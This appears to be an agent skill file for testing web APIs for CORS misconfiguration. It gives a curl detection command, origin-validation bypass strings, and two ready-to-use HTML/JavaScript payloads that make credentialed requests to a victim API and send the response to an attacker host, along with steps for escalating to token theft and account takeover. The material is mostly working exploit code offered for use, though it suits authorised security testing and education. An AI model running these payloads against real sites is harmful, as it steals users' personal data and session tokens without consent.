---
name: cors-misconfiguration
description: "CORS misconfiguration testing. Use when an authenticated API returns Access-Control-Allow-Credentials:true and you can influence the allowed origin."
metadata:
  user-invocable: "true"
---

# CORS Misconfiguration

## Shortcut
Send `Origin: https://evil.com` to a credentialed API endpoint and read the response headers. The exploitable combo is `Access-Control-Allow-Credentials: true` + an `Access-Control-Allow-Origin` you control (reflected origin, `null`, or a loose-regex bypass). Then host JS on your origin that does `withCredentials` fetch and exfiltrates the victim's response.

## Detection
```bash
curl -s -I https://target/api/me -H "Origin: https://evil.com" | grep -i access-control
```
- `ACAO: https://evil.com` + `ACAC: true` -> reflected origin, exploitable.
- `ACAO: null` + `ACAC: true` -> exploit from a sandboxed iframe.
- False positives: `ACAO: *` is NOT sent with credentials by the browser (no cookie theft) — only matters for unauth-but-internal data. A reflected origin without `ACAC: true` leaks only public, non-credentialed responses.

## Payloads
Reflected-origin exfil (host on evil.com):
```html
<script>
var r=new XMLHttpRequest();
r.onload=()=>fetch('https://attacker.net/log?d='+btoa(r.responseText));
r.open('GET','https://victim.com/api/me',true);r.withCredentials=true;r.send();
</script>
```
`null` origin (sandboxed data: iframe sends `Origin: null`):
```html
<iframe sandbox="allow-scripts" src="data:text/html,<script>
var r=new XMLHttpRequest();r.onload=()=>location='https://attacker.net/?'+encodeURIComponent(r.responseText);
r.open('GET','https://victim.com/api/me',true);r.withCredentials=true;r.send();</script>"></iframe>
```

## Bypasses
Bad origin validation:
```
Origin: https://evilexample.com        # prefix/suffix match passes
Origin: https://apiiexample.com        # unescaped dot in regex ^api.example.com$
Origin: https://example.com.evil.com   # suffix check
Origin: https://sub.example.com        # if any *.example.com trusted + you have XSS there
```
Trusted subdomain with XSS -> run the CORS exploit from there.

## Escalation & Impact
- Read the victim's API response = PII/token/CSRF-token theft. Chain a stolen CSRF token into state-changing requests -> ATO.
- Demonstrate by exfiltrating one account-scoped value (email, API key) to your server.

## Tools
- [Corsy](https://github.com/s0md3v/Corsy), [CORScanner](https://github.com/chenjj/CORScanner), Burp (manually tamper `Origin`).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CORS%20Misconfiguration
- https://portswigger.net/web-security/cors
